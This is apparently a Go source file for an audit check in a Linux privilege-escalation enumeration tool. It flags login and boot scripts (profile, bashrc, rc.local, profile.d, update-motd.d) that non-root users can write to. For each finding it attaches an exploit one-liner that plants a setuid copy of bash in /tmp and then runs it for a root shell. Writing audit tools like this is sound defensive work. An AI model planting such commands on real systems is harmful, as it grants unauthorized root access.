// Package loginprofiles implements check T-11.
//
// Documentation: docs/T-11-writable-login-profiles.md
package loginprofiles

import (
	"path"
	"sort"
	"strings"

	"linumerator/checks/probe"
)

// surface is one login or boot artifact that the shells, PAM or init run without
// anybody asking. Modifying it turns into code execution for the next account
// that logs in, which is why only these paths are inspected.
type surface struct {
	path      string
	pattern   string // file name suffix a snippet directory picks up, "" for any
	needsExec bool   // whether the file must carry the execute bit to be run
	runParts  bool   // directory is executed by run-parts, which skips dotted names
	effect    string // what runs the file
}

var files = []surface{
	{path: "/etc/profile", effect: "is sourced by every bash login shell"},
	{path: "/etc/bash.bashrc", effect: "is sourced by every interactive bash shell"},
	{path: "/etc/bashrc", effect: "is sourced by every interactive bash shell (RHEL family)"},
	{path: "/etc/zsh/zshrc", effect: "is sourced by every interactive zsh shell"},
	{path: "/etc/zsh/zprofile", effect: "is sourced by every zsh login shell"},
	{path: "/etc/environment", effect: "is read by pam_env and exported into every session"},
	{path: "/etc/rc.local", needsExec: true, effect: "is executed as root at the end of boot"},
	{path: "/etc/init.d/rc.local", needsExec: true, effect: "is executed as root at the end of boot"},
}

var snippetDirs = []surface{
	{path: "/etc/profile.d", pattern: ".sh", effect: "is sourced by /etc/profile at every login"},
	{path: "/etc/environment.d", pattern: ".conf", effect: "is read by systemd and pam_env for every session"},
	{path: "/etc/update-motd.d", needsExec: true, runParts: true, effect: "is executed as root by pam_motd during login"},
}

// Check reports login and boot scripts, and the snippet directories around
// them, that a non-root audience can modify.
func Check() (bool, string) {
	return scan(probe.System())
}

func scan(t probe.Target) (bool, string) {
	var findings []probe.Finding

	for _, item := range files {
		findings = append(findings, fileFinding(t, item)...)
	}
	for _, dir := range snippetDirs {
		findings = append(findings, dirFindings(t, dir)...)
	}

	sort.Slice(findings, func(i, j int) bool { return findings[i].Path < findings[j].Path })
	return probe.Verdict(t.Report(findings))
}

// fileFinding reports one automatically read or executed file when a non-root
// audience may change it.
func fileFinding(t probe.Target, item surface) []probe.Finding {
	perm, ok, _ := t.StatFile(item.path)
	if !ok || !runs(perm, item.needsExec) {
		return nil
	}

	finding, writable := t.Writable(perm, "append a command to a file that "+item.effect)
	if !writable {
		return nil
	}
	finding.Exploit = "echo 'cp /bin/bash /tmp/rb; chmod +s /tmp/rb' >> " + item.path + "   # then: /tmp/rb -p"
	return []probe.Finding{finding}
}

// dirFindings reports a snippet directory that may be written to, since one new
// file is enough, and then every snippet inside it.
func dirFindings(t probe.Target, dir surface) []probe.Finding {
	perm, err := t.Stat(dir.path)
	if err != nil || !perm.IsDir {
		return nil
	}

	finding, writable := t.Writable(perm, "add a new snippet that "+dir.effect)

	findings := []probe.Finding{}
	if writable {
		finding.Exploit = "echo 'cp /bin/bash /tmp/rb; chmod +s /tmp/rb' > " + path.Join(dir.path, snippetName(dir)) + "   # then: /tmp/rb -p"
		findings = append(findings, finding)
	}

	for _, entry := range t.Entries(dir.path) {
		name := entry.Name()
		if entry.IsDir() || (dir.pattern != "" && !strings.HasSuffix(name, dir.pattern)) {
			continue
		}
		// run-parts (update-motd.d) ignores names containing a dot, so an
		// executable README.txt there is never run: reporting it is a false positive.
		if dir.runParts && strings.Contains(name, ".") {
			continue
		}
		findings = append(findings, fileFinding(t, surface{
			path:      path.Join(dir.path, name),
			needsExec: dir.needsExec,
			effect:    dir.effect,
		})...)
	}

	return findings
}

// snippetName is a plausible new-snippet name for the exploit command, matching
// the directory's pattern and avoiding a dot where run-parts would skip it.
func snippetName(dir surface) string {
	if dir.pattern != "" {
		return "zz-evil" + dir.pattern
	}
	if dir.runParts {
		return "zzevil"
	}
	return "zz-evil"
}

// runs reports whether the file is executed at all. A script without the execute
// bit is never started, so its write bits cannot matter.
func runs(perm probe.Permission, needsExec bool) bool {
	return !needsExec || perm.Mode&0o111 != 0
}
